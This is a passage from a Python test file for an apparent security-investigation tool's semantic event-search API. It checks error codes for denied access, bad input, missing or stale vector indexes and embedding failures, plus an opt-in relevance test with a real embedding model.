    r = client.post(_url(inv_id), json=body, headers=intruder)
    assert (r.status_code, r.json()["detail"]["code"]) == (403, "investigation_access_denied")

    r = client.post(_url("00000000-0000-4000-8000-000000000000"), json=body, headers=headers)
    assert (r.status_code, r.json()["detail"]["code"]) == (404, "investigation_not_found")
    assert client.post(_url("not-a-uuid"), json=body, headers=headers).json()["detail"]["code"] == "investigation_not_found"

    for bad in ({"query": ""}, {"query": "x", "top_k": 500}, {"query": "x", "severity": ["nope"]}, {}):
        r = client.post(_url(inv_id), json=bad, headers=headers)
        assert r.status_code == 422, (bad, r.text)

    no_index_headers, no_index_inv = new_case()
    r = client.post(_url(no_index_inv), json=body, headers=no_index_headers)
    assert (r.status_code, r.json()["detail"]["code"]) == (404, "vector_index_missing")
    assert "build" in r.json()["detail"]["hint"]

    app.dependency_overrides[get_embedder] = lambda: EmbeddingService(model_name=tiny_model_dir_copy, device="cpu")
    r = client.post(_url(inv_id), json=body, headers=headers)
    assert (r.status_code, r.json()["detail"]["code"]) == (409, "vector_index_incompatible")
    assert r.json()["detail"]["issues"][0]["code"] == MODEL_MISMATCH

    app.dependency_overrides[get_embedder] = lambda: EmbeddingService(model_name="/definitely/not/a/model", device="cpu")
    r = client.post(_url(inv_id), json=body, headers=headers)
    assert (r.status_code, r.json()["detail"]["code"]) == (503, "embedding_unavailable")

    # an exploding embedder using the index's OWN model, so only the embedding step fails
    app.dependency_overrides[get_embedder] = lambda: _exploding_same_model(api_embedder)
    r = client.post(_url(inv_id), json=body, headers=headers)
    assert (r.status_code, r.json()["detail"]["code"]) == (500, "embedding_failed")

    app.dependency_overrides[get_embedder] = lambda: api_embedder
    rec = db.query(VectorIndex).filter_by(investigation_id=inv_id).one()
    path = idx.investigation_dir(inv_id) / rec.index_file
    path.write_bytes(path.read_bytes()[:-64])
    r = client.post(_url(inv_id), json=body, headers=headers)
    assert (r.status_code, r.json()["detail"]["code"]) == (409, "vector_index_inconsistent")


def _exploding_same_model(real: SpyEmbedder) -> ExplodingEmbedder:
    return ExplodingEmbedder(model_name=real._model_name, device="cpu")


def test_api_stale_index_is_a_409_not_a_result(client, db, case, api_embedder):
    headers, inv_id = case
    ev = event_by(db, inv_id, host="HOST-A")
    ev.host = "HOST-RENAMED"
    ev.command_line = "changed after indexing"
    db.commit()
    r = client.post(_url(inv_id), json={"query": "powershell", "min_score": 0.0}, headers=headers)
    assert (r.status_code, r.json()["detail"]["code"]) == (409, "vector_index_inconsistent")
    assert r.json()["detail"]["issues"][0]["code"] == STALE_METADATA


# =============================================================================================== #
# Scope guard: nothing beyond semantic retrieval was added
# =============================================================================================== #
def test_vector_retriever_name_still_resolves_and_hybrid_is_now_real():
    # Phase 2.4 replaced the hybrid stub (previously asserted to raise NotImplementedError); it is covered
    # by tests/test_hybrid_retrieval.py. The historical VectorRetriever alias must keep resolving.
    assert VectorRetriever is SemanticRetriever
    assert isinstance(HybridRetriever().semantic_retriever, SemanticRetriever)


# =============================================================================================== #
# Opt-in: genuine semantic relevance with the real default model (NOT run in the dev sandbox)
# =============================================================================================== #
@pytest.mark.real_model
@pytest.mark.skipif(
    os.environ.get("VERITRACE_TEST_REAL_MODEL") != "1",
    reason="opt-in: set VERITRACE_TEST_REAL_MODEL=1 (needs network or a cached BAAI/bge-small-en-v1.5)",
)
def test_real_model_ranks_a_paraphrase_of_the_event_first(db, retriever, idx, new_case, upload):
    real = EmbeddingService()  # the configured default model
    headers, inv_id = new_case()
    for name in ("a.log", "b.json", "c.csv"):
        upload(headers, inv_id, name)
    idx.build_index(db, inv_id, real)
    res = search(db, retriever, real, inv_id, query="Word document spawned PowerShell with an encoded command", top_k=3, min_score=0.0)
    assert any("powershell" in r.content.lower() for r in res.results[:2])
    assert math.isfinite(res.results[0].similarity_score)
    # report (not assert) what scores an unrelated query gets, to help calibrate RETRIEVAL_MIN_SCORE
    unrelated = search(db, retriever, real, inv_id, query="chocolate cake recipe with strawberries", top_k=3, min_score=0.0)
    print("unrelated-query top scores:", [round(r.similarity_score, 3) for r in unrelated.results])
